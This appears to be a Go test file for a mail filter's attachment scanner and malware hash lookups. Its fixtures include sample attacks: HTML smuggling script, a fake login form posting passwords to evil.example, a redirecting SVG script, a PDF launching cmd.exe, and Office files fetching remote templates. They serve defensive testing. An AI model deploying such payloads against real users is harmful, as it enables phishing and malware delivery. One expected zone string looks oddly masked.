package filter

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"net"
	"strings"
	"testing"

	"github.com/ownlabs-dev/ownmail/internal/mail/mailtest"
)

// encryptedZip builds a zip archive whose files are marked as encrypted
// (the content is not really encrypted; the scan only reads the mark).
func encryptedZip(t *testing.T, names ...string) []byte {
	var b bytes.Buffer
	w := zip.NewWriter(&b)
	for _, n := range names {
		fw, err := w.CreateHeader(&zip.FileHeader{Name: n, Method: zip.Store, Flags: 0x1})
		if err != nil {
			t.Fatal(err)
		}
		fw.Write([]byte("secret"))
	}
	w.Close()
	return b.Bytes()
}

func gzipOf(name string, body []byte) []byte {
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	w.Name = name
	w.Write(body)
	w.Close()
	return b.Bytes()
}

func tarOf(t *testing.T, files ...[2]string) []byte {
	var b bytes.Buffer
	w := tar.NewWriter(&b)
	for _, f := range files {
		if err := w.WriteHeader(&tar.Header{Name: f[0], Mode: 0o644, Size: int64(len(f[1])), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		w.Write([]byte(f[1]))
	}
	w.Close()
	return b.Bytes()
}

// isoImage is the start of a CD image: the mark of ISO 9660 at 0x8001.
func isoImage() []byte {
	b := make([]byte, 0x8100)
	copy(b[0x8001:], "CD001")
	return b
}

const docxType = "application/vnd.openxmlformats-officedocument.wordprocessingml.document"

func rels(target, mode string) string {
	return `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="` +
		target + `" TargetMode="` + mode + `"/></Relationships>`
}

func TestScanAttachments(t *testing.T) {
	inner := zipWith(t, [2]string{"invoice.pdf", string(windowsProgram())})
	// nest puts run.js into n archives in the attachment.
	nest := func(n int) []byte {
		b := zipWith(t, [2]string{"run.js", "x"})
		for i := 0; i < n; i++ {
			b = zipWith(t, [2]string{"inner.zip", string(b)})
		}
		return b
	}
	cases := []struct {
		name, msg, refused string
		reasons            []string
	}{
		// Names refused besides the old ones.
		{"app package", multipart(attachment("setup.appx", "application/octet-stream", []byte("x"))), "setup.appx", nil},
		{"internet shortcut", multipart(attachment("Rechnung.url", "application/octet-stream", []byte("[InternetShortcut]"))), "Rechnung.url", nil},
		{"help file name", multipart(attachment("manual.chm", "application/octet-stream", []byte("x"))), "manual.chm", nil},
		{"excel add-in", multipart(attachment("tool.xll", "application/octet-stream", []byte("x"))), "tool.xll", nil},
		// Archives in archives and other kinds of archives.
		{"zip in zip", multipart(attachment("photos.zip", "application/zip", zipWith(t, [2]string{"more.zip", string(inner)}))), "invoice.pdf", nil},
		{"name in zip in zip", multipart(attachment("photos.zip", "application/zip", zipWith(t, [2]string{"more.zip", string(zipOf(t, "x.vbs"))}))), "x.vbs", nil},
		{"as deep as looked", multipart(attachment("a.zip", "application/zip", nest(maxArchiveDepth))), "run.js", nil},
		{"deeper than looked", multipart(attachment("a.zip", "application/zip", nest(maxArchiveDepth+1))), "", nil},
		{"gzip with a program", multipart(attachment("report.gz", "application/gzip", gzipOf("report.pdf", windowsProgram()))), "report.pdf", nil},
		{"gzip of a refused name", multipart(attachment("run.js.gz", "application/gzip", gzipOf("", []byte("alert(1)")))), "run.js", nil},
		{"tar.gz", multipart(attachment("files.tgz", "application/gzip", gzipOf("", tarOf(t, [2]string{"readme.txt", "hi"}, [2]string{"bin/tool", string(windowsProgram())})))), "bin/tool", nil},
		{"tar with a name", multipart(attachment("files.tar", "application/x-tar", tarOf(t, [2]string{"start.bat", "echo"}))), "start.bat", nil},
		{"clean tar", multipart(attachment("files.tar", "application/x-tar", tarOf(t, [2]string{"readme.txt", "hi"}))), "", nil},
		// Archives with a password.
		{"encrypted zip", multipart(attachment("invoice.zip", "application/zip", encryptedZip(t, "invoice.pdf"))), "", []string{"attachment-encrypted"}},
		{"encrypted zip with an archive", multipart(attachment("invoice.zip", "application/zip", encryptedZip(t, "invoice.7z"))), "invoice.7z", nil},
		{"encrypted zip with a refused name", multipart(attachment("invoice.zip", "application/zip", encryptedZip(t, "invoice.exe"))), "invoice.exe", nil},
		// What files are, whatever their name.
		{"disk image named pdf", multipart(attachment("scan.pdf", "application/pdf", isoImage())), "scan.pdf", nil},
		{"shortcut named txt", multipart(attachment("notes.txt", "text/plain", append(append([]byte{}, lnkMagic...), make([]byte, 60)...))), "notes.txt", nil},
		{"help file named doc", multipart(attachment("letter.doc", "application/msword", []byte("ITSF\x03\x00\x00\x00rest"))), "letter.doc", nil},
		// HTML and SVG.
		{"html smuggling", multipart(attachment("Rechnung.html", "text/html", []byte(`<html><script>var d=atob("TVqQ");var b=new Blob([d]);var a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='r.zip';a.click()</script></html>`))), "Rechnung.html", nil},
		{"html smuggling without a name", multipart("Content-Type: application/octet-stream\r\nContent-Transfer-Encoding: base64\r\n\r\n" + b64(`<!DOCTYPE html><script>navigator.msSaveOrOpenBlob(new Blob([atob("x")]),"a.iso")</script>`)), "attachment", nil},
		{"login page", multipart(attachment("Microsoft.htm", "text/html", []byte(`<html><form action="https://evil.example/p"><input type="password" name="p"></form></html>`))), "", []string{"attachment-login-page"}},
		{"plain html", multipart(attachment("newsletter.html", "text/html", []byte(`<html><body><p>Hello</p><a href="https://example.com">more</a></body></html>`))), "", nil},
		{"svg with script", multipart(attachment("logo.svg", "image/svg+xml", []byte(`<svg xmlns="http://www.w3.org/2000/svg"><script>location='https://evil.example'</script></svg>`))), "logo.svg", nil},
		{"svg with onload", multipart(attachment("chart.svg", "image/svg+xml", []byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('x')"><rect/></svg>`))), "chart.svg", nil},
		{"plain svg", multipart(attachment("logo.svg", "image/svg+xml", []byte(`<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>`))), "", nil},
		// PDF, RTF and Office documents.
		{"pdf that starts a program", multipart(attachment("doc.pdf", "application/pdf", []byte("%PDF-1.7\n1 0 obj <</OpenAction <</S /Launch /F (cmd.exe)>>>> endobj"))), "doc.pdf", nil},
		{"pdf with an escaped launch", multipart(attachment("doc.pdf", "application/pdf", []byte("%PDF-1.7\n1 0 obj <</S /L#61unch>> endobj"))), "doc.pdf", nil},
		{"pdf with javascript", multipart(attachment("form.pdf", "application/pdf", []byte("%PDF-1.7\n1 0 obj <</S /JavaScript /JS (app.alert(1))>> endobj"))), "", []string{"attachment-pdf-script"}},
		{"plain pdf", multipart(attachment("form.pdf", "application/pdf", []byte("%PDF-1.7\n1 0 obj <</Type /Catalog /JSONData 1>> endobj"))), "", nil},
		{"rtf with an object", multipart(attachment("letter.rtf", "application/rtf", []byte(`{\rtf1{\object\objemb{\*\objclass Equation.3}\objdata 0105000002}}`))), "", []string{"attachment-rtf-object"}},
		{"document with a template from the internet", multipart(attachment("cv.docx", docxType, zipWith(t, [2]string{"word/document.xml", "<w/>"}, [2]string{"word/_rels/settings.xml.rels", rels("https://evil.example/t.dotm", "External")}))), "", []string{"attachment-remote-template"}},
		{"document with an mhtml link", multipart(attachment("cv.docx", docxType, zipWith(t, [2]string{"word/document.xml", "<w/>"}, [2]string{"word/_rels/document.xml.rels", rels("mhtml:https://evil.example/x.html!x-usc:https://evil.example/x.html", "External")}))), "word/_rels/document.xml.rels", nil},
		{"document with a local template", multipart(attachment("cv.docx", docxType, zipWith(t, [2]string{"word/document.xml", "<w/>"}, [2]string{"word/_rels/settings.xml.rels", rels("Normal.dotm", "Internal")}))), "", nil},
	}
	for _, c := range cases {
		a := ScanAttachments(strings.NewReader(c.msg))
		if a.Refused != c.refused || !a.Parsed {
			t.Errorf("%s: refused %q parsed %v, want %q", c.name, a.Refused, a.Parsed, c.refused)
		}
		if strings.Join(a.Score.Reasons, " ") != strings.Join(c.reasons, " ") {
			t.Errorf("%s: reasons %q, want %q", c.name, a.Score.Reasons, c.reasons)
		}
	}
}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func TestScanAttachmentsFiles(t *testing.T) {
	doc := []byte("%PDF-1.7 a document")
	msg := multipart(
		attachment("doc.pdf", "application/pdf", doc),
		attachment("photo.jpg", "image/jpeg", []byte("jpeg data")),
		attachment("files.zip", "application/zip", zipWith(t, [2]string{"inner.txt", "inside"})),
	)
	a := ScanAttachments(strings.NewReader(msg))
	var names []string
	for _, f := range a.Files {
		names = append(names, f.Name)
	}
	// Pictures are not looked up; files in archives are.
	if strings.Join(names, ",") != "doc.pdf,files.zip,inner.txt" {
		t.Fatalf("files %q", names)
	}
	if a.Files[0].SHA256 != sha256.Sum256(doc) || a.Files[0].SHA1 != sha1.Sum(doc) {
		t.Fatal("checksums of doc.pdf")
	}
	if a.Files[2].SHA256 != sha256.Sum256([]byte("inside")) {
		t.Fatal("checksum of the file in the archive")
	}
}

func TestKnownMalware(t *testing.T) {
	bad, odd, sus, clean := []byte("malware"), []byte("rarely detected"), []byte("suspicious"), []byte("clean")
	cymru := func(b []byte) string { s := sha1.Sum(b); return hex.EncodeToString(s[:]) + ".malware.hash.cymru.com" }
	spamhaus := func(b []byte) string {
		s := sha256.Sum256(b)
		return base32.StdEncoding.WithPadding(base32.NoPadding).EncodeToString(s[:]) + "._file.key.hbl.dq.spamhaus.net"
	}
	file := func(name string, b []byte) File { return File{Name: name, SHA1: sha1.Sum(b), SHA256: sha256.Sum256(b)} }
	f := New(Options{
		Resolver: &mailtest.Resolver{
			TXT: map[string][]string{cymru(bad): {"1796586280 97"}, cymru(odd): {"1796586280 12"}},
			IP: map[string][]net.IPAddr{
				spamhaus(bad):   ip4("127.0.3.10"),
				spamhaus(sus):   ip4("127.0.3.15"),
				spamhaus(clean): ip4("127.255.255.252"),
			},
		},
	})
	ctx := context.Background()
	both := []string{"malware.hash.cymru.com", "key.hbl.dq.spamhaus.net"}
	if m := f.KnownMalware(ctx, []File{file("ok.pdf", []byte("other")), file("x.pdf", bad)}, both[:1]); m.Refused != "x.pdf" || m.Zone != "malware.hash.cymru.com" {
		t.Errorf("cymru: %+v", m)
	}
	if m := f.KnownMalware(ctx, []File{file("x.pdf", bad)}, both[1:]); m.Refused != "x.pdf" || m.Zone != "••••.hbl.dq.spamhaus.net" {
		t.Errorf("spamhaus: %+v", m)
	}
	if m := f.KnownMalware(ctx, []File{file("y.pdf", odd)}, both); m.Refused != "" || m.Score.String() != "3 (malware-suspicious)" {
		t.Errorf("rarely detected: %+v", m)
	}
	if m := f.KnownMalware(ctx, []File{file("z.pdf", sus)}, both); m.Refused != "" || m.Score.Points != PointsSuspiciousFile {
		t.Errorf("suspicious: %+v", m)
	}
	if m := f.KnownMalware(ctx, []File{file("c.pdf", clean)}, both); m.Refused != "" || m.Score.Points != 0 {
		t.Errorf("clean: %+v", m)
	}
	if m := f.KnownMalware(ctx, []File{file("x.pdf", bad)}, nil); m.Refused != "" {
		t.Errorf("no lists: %+v", m)
	}
}
